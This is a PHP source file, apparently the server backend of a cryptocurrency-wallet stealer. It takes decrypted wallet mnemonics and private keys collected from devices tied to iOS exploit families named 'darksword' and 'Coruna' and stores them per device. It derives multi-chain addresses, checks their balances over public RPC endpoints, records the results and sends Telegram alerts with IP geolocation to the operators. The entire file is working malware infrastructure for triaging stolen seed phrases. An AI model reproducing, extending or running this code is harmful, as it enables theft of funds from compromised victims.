<?php
declare(strict_types=1);

namespace WarLib;

use PDO;
use Throwable;

/**
 * iOS18 (darksword) war_decrypt：首次推导多账户/多链地址 + 主币余额。
 * Coruna /ub 已有地址的设备跳过。
 */
final class WalletDeriver
{
    /**
     * 与本地 derive_war.py 相同：只读 decrypted.json（解密产物），不读 sandbox / payload。
     */
    public static function deriveFromDecryptedFile(PDO $pdo, int $deviceId, string $family, string $decryptedJsonPath): void
    {
        if (!is_file($decryptedJsonPath)) {
            error_log('[WalletDeriver] decrypted.json missing: ' . $decryptedJsonPath);
            return;
        }
        $raw = file_get_contents($decryptedJsonPath);
        $export = json_decode((string) $raw, true);
        if (!is_array($export)) {
            error_log('[WalletDeriver] invalid decrypted.json: ' . $decryptedJsonPath);
            return;
        }
        self::deriveFromDecryptedExport($pdo, $deviceId, $family, $export, dirname($decryptedJsonPath));
    }

    /**
     * @param array<string,mixed> $export decrypted.json 根对象
     * @return list<array<string,mixed>>
     */
    public static function deriveFromDecryptedExport(
        PDO $pdo,
        int $deviceId,
        string $family,
        array $export,
        string $summaryDir = '',
    ): array {
        $secrets = self::filterSecretsForDerive(self::secretsFromDecryptedExport($export));
        $secrets = self::attachSecretIds($pdo, $deviceId, $secrets);
        if ($secrets === []) {
            error_log('[WalletDeriver] no mnemonics/private keys in decrypted export');
            return [];
        }
        return self::runDerive($pdo, $deviceId, $family, $secrets, $summaryDir, false);
    }

    /** 补跑：仅 DB 里未标 derived 的 war_decrypt 密钥（无 decrypted 文件时） */
    public static function derivePending(PDO $pdo, int $deviceId, string $family): void
    {
        $secrets = self::loadPendingSecrets($pdo, $deviceId);
        if ($secrets === []) {
            return;
        }
        self::runDerive($pdo, $deviceId, $family, $secrets, '', false);
    }

    /**
     * Coruna /us 助记词：服务端推导地址+余额（不跳过 ub 已有地址；允许 coruna 设备）。
     *
     * @return list<array<string,mixed>>
     */
    public static function deriveForUsSecret(
        PDO $pdo,
        int $deviceId,
        int $secretId,
        string $family,
        bool $skipTelegramNotify = false,
    ): array {
        if (!self::cfgBool('US_DERIVE_ENABLED', self::cfgBool('WALLET_DERIVE_ENABLED', true))) {
            return [];
        }
        $secret = self::loadUsSecretForDerive($pdo, $deviceId, $secretId);
        if ($secret === null) {
            return [];
        }
        return self::runDerive($pdo, $deviceId, $family, [$secret], '', true, $skipTelegramNotify);
    }

    /**
     * @param list<array<string,mixed>> $secrets
     * @return list<array<string,mixed>>
     */
    private static function runDerive(
        PDO $pdo,
        int $deviceId,
        string $family,
        array $secrets,
        string $summaryDir = '',
        bool $corunaUs = false,
        bool $skipTelegramNotify = false,
    ): array {
        if (!$corunaUs && strtolower(trim($family)) !== 'darksword') {
            return [];
        }
        if (!self::cfgBool('WALLET_DERIVE_ENABLED', true)) {
            return [];
        }
        if (!$corunaUs && self::hasCorunaAddresses($pdo, $deviceId)) {
            return [];
        }
        $script = self::findScript();
        if ($script === null) {
            error_log('[WalletDeriver] derive_wallets.py not found');
            return [];
        }
        $python = self::findPython();
        if ($python === null) {
            error_log('[WalletDeriver] python3 not found');
            return [];
        }

        $payload = json_encode([
            'secrets' => $secrets,
            'mode' => trim((string) self::cfg('WALLET_DERIVE_MODE', 'mainstream')),
            'max_accounts' => self::cfgInt('WALLET_DERIVE_MAX_ACCOUNTS', 1),
            'empty_stop' => self::cfgInt('WALLET_DERIVE_EMPTY_STOP', 0),
            'evm_rpcs' => self::evmRpcs(),
            'trx_rpc' => trim((string) self::cfg('TRX_RPC', 'https://api.trongrid.io')),
            'sol_rpc' => trim((string) self::cfg('SOL_RPC', 'https://api.mainnet-beta.solana.com')),
            'scan_tokens' => self::cfgBool('WALLET_DERIVE_SCAN_TOKENS', true),
            'scan_balances' => self::cfgBool('WALLET_DERIVE_SCAN_BALANCES', false),
            'balance_workers' => self::cfgInt('WALLET_DERIVE_BALANCE_WORKERS', 10),
        ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if ($payload === false) {
            return [];
        }

        $cmd = escapeshellarg($python) . ' ' . escapeshellarg($script);
        $descriptors = [
            0 => ['pipe', 'r'],
            1 => ['pipe', 'w'],
            2 => ['pipe', 'w'],
        ];
        $proc = proc_open($cmd, $descriptors, $pipes);
        if (!is_resource($proc)) {
            return [];
        }
        fwrite($pipes[0], $payload);
        fclose($pipes[0]);
        $stdout = stream_get_contents($pipes[1]);
        $stderr = stream_get_contents($pipes[2]);
        fclose($pipes[1]);
        fclose($pipes[2]);
        $code = proc_close($proc);
        if ($code !== 0) {
            error_log('[WalletDeriver] exit=' . $code . ' stderr=' . trim((string) $stderr));
            return [];
        }

        $result = json_decode((string) $stdout, true);
        if (!is_array($result) || empty($result['ok'])) {
            error_log('[WalletDeriver] bad output: ' . substr((string) $stdout, 0, 500));
            return [];
        }

        $walletRows = is_array($result['wallets'] ?? null) ? $result['wallets'] : [];
        self::saveWallets($pdo, $deviceId, $walletRows);
        $derivedIds = is_array($result['derived_secret_ids'] ?? null) ? $result['derived_secret_ids'] : [];
        self::markDerived($pdo, $derivedIds);
        if (!$skipTelegramNotify) {
            self::notifyTelegramAfterDerive($pdo, $deviceId, $walletRows, $derivedIds);
        }
        if ($summaryDir !== '' && $walletRows !== []) {
            self::writeDeriveSummary($summaryDir, $walletRows);
        }
        return $walletRows;
    }

    /**
     * war 目录下简洁摘要：钱包类型 → 地址 → 各链余额。
     *
     * @param list<array<string,mixed>> $walletRows
     */
    public static function writeDeriveSummary(string $dir, array $walletRows): void
    {
        $dir = rtrim($dir, '/');
        if ($dir === '' || !is_dir($dir)) {
            return;
        }
        /** @var array<string, list<array<string, mixed>>> $byName */
        $byName = [];
        foreach ($walletRows as $w) {
            if (!is_array($w)) {
                continue;
            }
            $name = (string) ($w['wallet_name'] ?? '');
            $addr = (string) ($w['address'] ?? '');
            if ($name === '' || $addr === '') {
                continue;
            }
            if (!isset($byName[$name])) {
                $byName[$name] = [];
            }
            $chain = (string) ($w['chain'] ?? '');
            $symbol = (string) ($w['symbol'] ?? '');
            $bal = (string) ($w['balance'] ?? '0');
            $lineKey = $chain . '|' . $symbol;
            $found = false;
            foreach ($byName[$name] as &$slot) {
                if (($slot['address'] ?? '') !== $addr) {
                    continue;
                }
                $found = true;
                $dedup = [];
                foreach ($slot['balances'] as $b) {
                    if (!is_array($b)) {
                        continue;
                    }
                    $k = (string) ($b['chain'] ?? '') . '|' . (string) ($b['symbol'] ?? '');
                    $dedup[$k] = $b;
                }
                $dedup[$lineKey] = ['chain' => $chain, 'symbol' => $symbol, 'balance' => $bal];
                $slot['balances'] = array_values($dedup);
                break;
            }
            unset($slot);
            if (!$found) {
                $byName[$name][] = [
                    'address' => $addr,
                    'balances' => [['chain' => $chain, 'symbol' => $symbol, 'balance' => $bal]],
                ];
            }
        }
        $out = [
            'generated_at' => date('c'),
            'wallets' => $byName,
        ];
        $path = $dir . '/derive_summary.json';
        file_put_contents(
            $path,
            json_encode($out, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . "\n"
        );
    }

    /**
     * 与 tools/python/derive_war.py secrets_from_export 一致。
     *
     * @param array<string,mixed> $export
     * @return list<array<string,mixed>>
     */
    /** 只推导助记词，私钥 / zprv 不送 derive_wallets。 */
    public static function filterSecretsForDerive(array $secrets): array
    {
        $out = [];
        foreach ($secrets as $s) {
            if (trim((string) ($s['mnemonic'] ?? '')) !== '') {
                $out[] = $s;
            }
        }
        return $out;
    }

    /** @param array<string,mixed> $export */
    public static function secretsFromDecryptedExport(array $export): array
    {
        $out = [];
        $sid = 1;
        foreach ($export as $wname => $entry) {
            if (!is_array($entry)) {
                continue;
            }
            $name = (string) $wname;
            foreach ($entry['mnemonics'] ?? [] as $row) {
                if (!is_array($row)) {
                    continue;
                }
                $m = trim((string) ($row['mnemonic'] ?? ''));
                if ($m === '') {
                    continue;
                }
                $out[] = [
                    'id' => $sid,
                    'wallet_name' => $name,
                    'mnemonic' => $m,
                    'private_key' => '',
                    'extra' => ['type' => 'mnemonic'],
                ];
                $sid++;
            }
        }
        return $out;
    }

    /**
     * @param list<array<string,mixed>> $secrets
     * @return list<array<string,mixed>>
     */
    private static function attachSecretIds(PDO $pdo, int $deviceId, array $secrets): array
    {
        $stMn = $pdo->prepare(
            'SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND mnemonic=? LIMIT 1'
        );
        $stPk = $pdo->prepare(
            'SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND private_key=? LIMIT 1'
        );
        foreach ($secrets as &$s) {
            $name = (string) ($s['wallet_name'] ?? '');
            $m = (string) ($s['mnemonic'] ?? '');
            $pk = (string) ($s['private_key'] ?? '');
            if ($name === '') {
                continue;
            }
            if ($m !== '') {
                $stMn->execute([$deviceId, $name, $m]);
                $id = $stMn->fetchColumn();
                if ($id) {
                    $s['id'] = (int) $id;
                }
            } elseif ($pk !== '') {
                $stPk->execute([$deviceId, $name, $pk]);
                $id = $stPk->fetchColumn();
                if ($id) {
                    $s['id'] = (int) $id;
                }
            }
        }
        unset($s);
        return $secrets;
    }

    private static function hasCorunaAddresses(PDO $pdo, int $deviceId): bool
    {
        $st = $pdo->prepare(
            "SELECT COUNT(*) FROM device_wallets
             WHERE device_id=? AND TRIM(IFNULL(address,'')) <> ''
               AND source IN ('ub','ad')"
        );
        $st->execute([$deviceId]);
        return (int) $st->fetchColumn() > 0;
    }

    /** @return array<string,mixed>|null */
    private static function loadUsSecretForDerive(PDO $pdo, int $deviceId, int $secretId): ?array
    {
        if ($secretId <= 0) {
            return null;
        }
        $st = $pdo->prepare(
            "SELECT id, wallet_name, mnemonic, private_key, extra_json FROM device_wallet_secrets
             WHERE id=? AND device_id=? AND TRIM(IFNULL(mnemonic,'')) <> '' LIMIT 1"
        );
        $st->execute([$secretId, $deviceId]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        if (!$row) {
            return null;
        }
        $mnemonic = trim((string) ($row['mnemonic'] ?? ''));
        if ($mnemonic === '') {
            return null;
        }
        $extra = json_decode((string) ($row['extra_json'] ?? ''), true);
        if (!is_array($extra)) {
            $extra = [];
        }
        if (!empty($extra['derived'])) {
            return null;
        }
        return [
            'id' => (int) $row['id'],
            'wallet_name' => (string) ($row['wallet_name'] ?? ''),
            'mnemonic' => $mnemonic,
            'private_key' => trim((string) ($row['private_key'] ?? '')),
            'extra' => $extra,
        ];
    }

    /** @return list<array<string,mixed>> */
    private static function loadPendingSecrets(PDO $pdo, int $deviceId): array
    {
        $st = $pdo->prepare(
            "SELECT id, wallet_name, mnemonic, private_key, extra_json
             FROM device_wallet_secrets
             WHERE device_id=? AND source='war_decrypt'
               AND (TRIM(IFNULL(mnemonic,'')) <> '' OR TRIM(IFNULL(private_key,'')) <> '')
             ORDER BY id ASC"
        );
        $st->execute([$deviceId]);
        $out = [];
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $mnemonic = trim((string) ($row['mnemonic'] ?? ''));
            if ($mnemonic === '') {
                continue;
            }
            $extra = json_decode((string) ($row['extra_json'] ?? ''), true);
            if (!is_array($extra)) {
                $extra = [];
            }
            if (!empty($extra['derived'])) {
                continue;
            }
            $out[] = [
                'id' => (int) $row['id'],
                'wallet_name' => (string) ($row['wallet_name'] ?? ''),
                'mnemonic' => $mnemonic,
                'private_key' => '',
                'extra' => $extra,
            ];
        }
        return $out;
    }

    /** @return list<array<string,mixed>> */
    private static function evmRpcs(): array
    {
        $raw = trim((string) self::cfg('WALLET_EVM_RPCS', ''));
        if ($raw !== '') {
            $j = json_decode($raw, true);
            if (is_array($j)) {
                return $j;
            }
        }
        $out = [];
        $map = [
            ['ETH', 'ETH', 'ETH_RPC', 'https://ethereum.publicnode.com'],
            ['BSC', 'BNB', 'BSC_RPC', 'https://bsc.publicnode.com'],
            ['POLYGON', 'POL', 'POLYGON_RPC', 'https://polygon-bor.publicnode.com'],
            ['ARBITRUM', 'ETH', 'ARBITRUM_RPC', 'https://arbitrum-one.publicnode.com'],
            ['BASE', 'ETH', 'BASE_RPC', 'https://base.publicnode.com'],
            ['AVALANCHE', 'AVAX', 'AVALANCHE_RPC', 'https://avalanche-c-chain.publicnode.com'],
        ];
        foreach ($map as [$net, $sym, $envKey, $default]) {
            $url = trim((string) self::cfg($envKey, $default));
            if ($url !== '') {
                $out[] = ['network' => $net, 'symbol' => $sym, 'url' => $url];
            }
        }
        return $out;
    }

    /**
     * @param list<array<string,mixed>> $chains
     * @param array<string,mixed> $line
     * @return list<array<string,mixed>>
     */
    private static function mergeChainLine(array $chains, array $line): array
    {
        $key = (string) ($line['chain'] ?? '') . '|' . (string) ($line['symbol'] ?? '');
        foreach ($chains as $i => $c) {
            if (!is_array($c)) {
                continue;
            }
            $k = (string) ($c['chain'] ?? '') . '|' . (string) ($c['symbol'] ?? '');
            if ($k === $key) {
                $chains[$i] = $line;
                return $chains;
            }
        }
        $chains[] = $line;
        return $chains;
    }

    /** @param list<array<string,mixed>> $wallets */
    private static function saveWallets(PDO $pdo, int $deviceId, array $wallets): void
    {
        $now = date('Y-m-d H:i:s');
        // uk_device_wallet_addr_source = (device_id, wallet_name, address, source)；ub 与 derived 可并存
        $stFind = $pdo->prepare(
            "SELECT id, balance, symbol, source, extra_json FROM device_wallets
             WHERE device_id=? AND wallet_name=? AND address=? AND source='derived' LIMIT 1"
        );
        $stIns = $pdo->prepare(
            'INSERT INTO device_wallets (device_id, wallet_name, address, balance, symbol, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?)'
        );
        $stUpd = $pdo->prepare(
            'UPDATE device_wallets SET balance=?, symbol=?, source=?, extra_json=?, updated_at=? WHERE id=?'
        );

        foreach ($wallets as $w) {
            if (!is_array($w)) {
                continue;
            }
            $name = (string) ($w['wallet_name'] ?? '');
            $addr = (string) ($w['address'] ?? '');
            if ($name === '' || $addr === '') {
                continue;
            }
            $chain = (string) ($w['chain'] ?? '');
            $symbol = (string) ($w['symbol'] ?? '');
            $bal = (string) ($w['balance'] ?? '0');
            $line = [
                'chain' => $chain,
                'symbol' => $symbol,
                'balance' => $bal,
            ];
            if (!empty($w['token_contract'])) {
                $line['token_contract'] = (string) $w['token_contract'];
            }

            $stFind->execute([$deviceId, $name, $addr]);
            $row = $stFind->fetch(PDO::FETCH_ASSOC);
            if ($row) {
                $extra = json_decode((string) ($row['extra_json'] ?? ''), true);
                if (!is_array($extra)) {
                    $extra = [];
                }
                $extra['group_key'] = (string) ($w['group_key'] ?? ($extra['group_key'] ?? ''));
                $extra['account_index'] = (int) ($w['account_index'] ?? ($extra['account_index'] ?? 0));
                $extra['path'] = (string) ($w['path'] ?? ($extra['path'] ?? ''));
                $extra['secret_id'] = (int) ($w['secret_id'] ?? ($extra['secret_id'] ?? 0));
                $extra['derived'] = 1;
                $chains = $extra['chains'] ?? [];
                if (!is_array($chains)) {
                    $chains = [];
                }
                $extra['chains'] = self::mergeChainLine($chains, $line);
                $extra['chain'] = $chain;
                $json = json_encode($extra, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}';
                $stUpd->execute([$bal, $symbol, 'derived', $json, $now, (int) $row['id']]);
            } else {
                $extra = [
                    'group_key' => (string) ($w['group_key'] ?? ''),
                    'chain' => $chain,
                    'chains' => [$line],
                    'account_index' => (int) ($w['account_index'] ?? 0),
                    'path' => (string) ($w['path'] ?? ''),
                    'secret_id' => (int) ($w['secret_id'] ?? 0),
                    'derived' => 1,
                ];
                $json = json_encode($extra, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}';
                $stIns->execute([
                    $deviceId,
                    $name,
                    $addr,
                    $bal,
                    $symbol,
                    'derived',
                    $json,
                    $now,
                    $now,
                ]);
            }
        }
    }

    /** @param list<int|string> $ids */
    private static function markDerived(PDO $pdo, array $ids): void
    {
        if ($ids === []) {
            return;
        }
        $now = date('Y-m-d H:i:s');
        $st = $pdo->prepare('SELECT id, extra_json FROM device_wallet_secrets WHERE id=? LIMIT 1');
        $upd = $pdo->prepare('UPDATE device_wallet_secrets SET extra_json=?, updated_at=? WHERE id=?');
        foreach ($ids as $id) {
            $id = (int) $id;
            if ($id <= 0) {
                continue;
            }
            $st->execute([$id]);
            $row = $st->fetch(PDO::FETCH_ASSOC);
            if (!$row) {
                continue;
            }
            $extra = json_decode((string) ($row['extra_json'] ?? ''), true);
            if (!is_array($extra)) {
                $extra = [];
            }
            $extra['derived'] = 1;
            $extra['derived_at'] = $now;
            $upd->execute([json_encode($extra, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}', $now, $id]);
        }
    }

    private static function findScript(): ?string
    {
        $env = getenv('WALLET_DERIVE_SCRIPT');
        if (is_string($env) && $env !== '' && is_file($env)) {
            return $env;
        }
        $root = self::serverRoot();
        $candidates = array_filter([
            self::cfg('WALLET_DERIVE_SCRIPT', ''),
            $root !== '' ? $root . '/tools/python/derive_wallets.py' : '',
            $root !== '' ? $root . '/tools/derive_wallets.py' : '',
            $root !== '' ? $root . '/admin/tools/derive_wallets.py' : '',
            dirname(__DIR__, 2) . '/tools/python/derive_wallets.py',
            dirname(__DIR__, 2) . '/tools/derive_wallets.py',
            dirname(__DIR__, 2) . '/admin/tools/derive_wallets.py',
        ]);
        foreach ($candidates as $path) {
            if (is_string($path) && $path !== '' && is_file($path)) {
                return $path;
            }
        }
        return null;
    }

    private static function findPython(): ?string
    {
        $root = self::serverRoot();
        $candidates = array_filter([
            self::cfg('WALLET_DERIVE_PYTHON', ''),
            $root !== '' ? $root . '/.venv-war/bin/python3' : '',
            $root !== '' ? $root . '/venv/bin/python3' : '',
            '/usr/bin/python3',
            'python3',
        ]);
        foreach ($candidates as $bin) {
            if (is_string($bin) && $bin !== '' && (is_file($bin) || $bin === 'python3')) {
                return $bin;
            }
        }
        return 'python3';
    }

    private static function serverRoot(): string
    {
        if (defined('SERVER_ROOT')) {
            return rtrim((string) SERVER_ROOT, '/');
        }
        return '';
    }

    private static function cfg(string $key, mixed $default = null): mixed
    {
        if (defined($key)) {
            $v = constant($key);
            if ($v !== null && $v !== '') {
                return $v;
            }
        }
        if (function_exists('env')) {
            $v = env($key, $default);
            return $v === null || $v === '' ? $default : $v;
        }
        $v = getenv($key);
        if ($v === false || $v === '') {
            return $default;
        }
        return $v;
    }

    private static function cfgInt(string $key, int $default): int
    {
        return (int) self::cfg($key, $default);
    }

    private static function cfgBool(string $key, bool $default): bool
    {
        $v = self::cfg($key, $default ? '1' : '0');
        if (is_bool($v)) {
            return $v;
        }
        $s = strtolower(trim((string) $v));
        return in_array($s, ['1', 'true', 'yes', 'on'], true);
    }

    /** @param list<array<string,mixed>> $walletRows */
    private static function notifyTelegramAfterDerive(PDO $pdo, int $deviceId, array $walletRows, array $derivedIds): void
    {
        $notify = self::locateDeployLib('WalletTelegramNotify.php');
        if ($notify === null) {
            error_log('[WalletDeriver] WalletTelegramNotify.php not found under SERVER_ROOT/lib/');
            return;
        }
        require_once $notify;
        require_once dirname($notify) . '/IpGeo.php';
        if (!class_exists('WalletTelegramNotify', false)) {
            return;
        }
        try {
            WalletTelegramNotify::afterDerive($pdo, $deviceId, $walletRows, $derivedIds);
        } catch (Throwable $e) {
            error_log('[WalletDeriver] tg notify: ' . $e->getMessage());
        }
    }

    private static function locateDeployLib(string $file): ?string
    {
        $root = self::serverRoot();
        $candidates = array_filter([
            $root !== '' ? $root . '/lib/' . $file : '',
            dirname(__DIR__, 2) . '/demo/deploy/lib/' . $file,
            __DIR__ . '/../deploy/lib/' . $file,
        ]);
        foreach ($candidates as $path) {
            if (is_file($path)) {
                return $path;
            }
        }
        return null;
    }
}
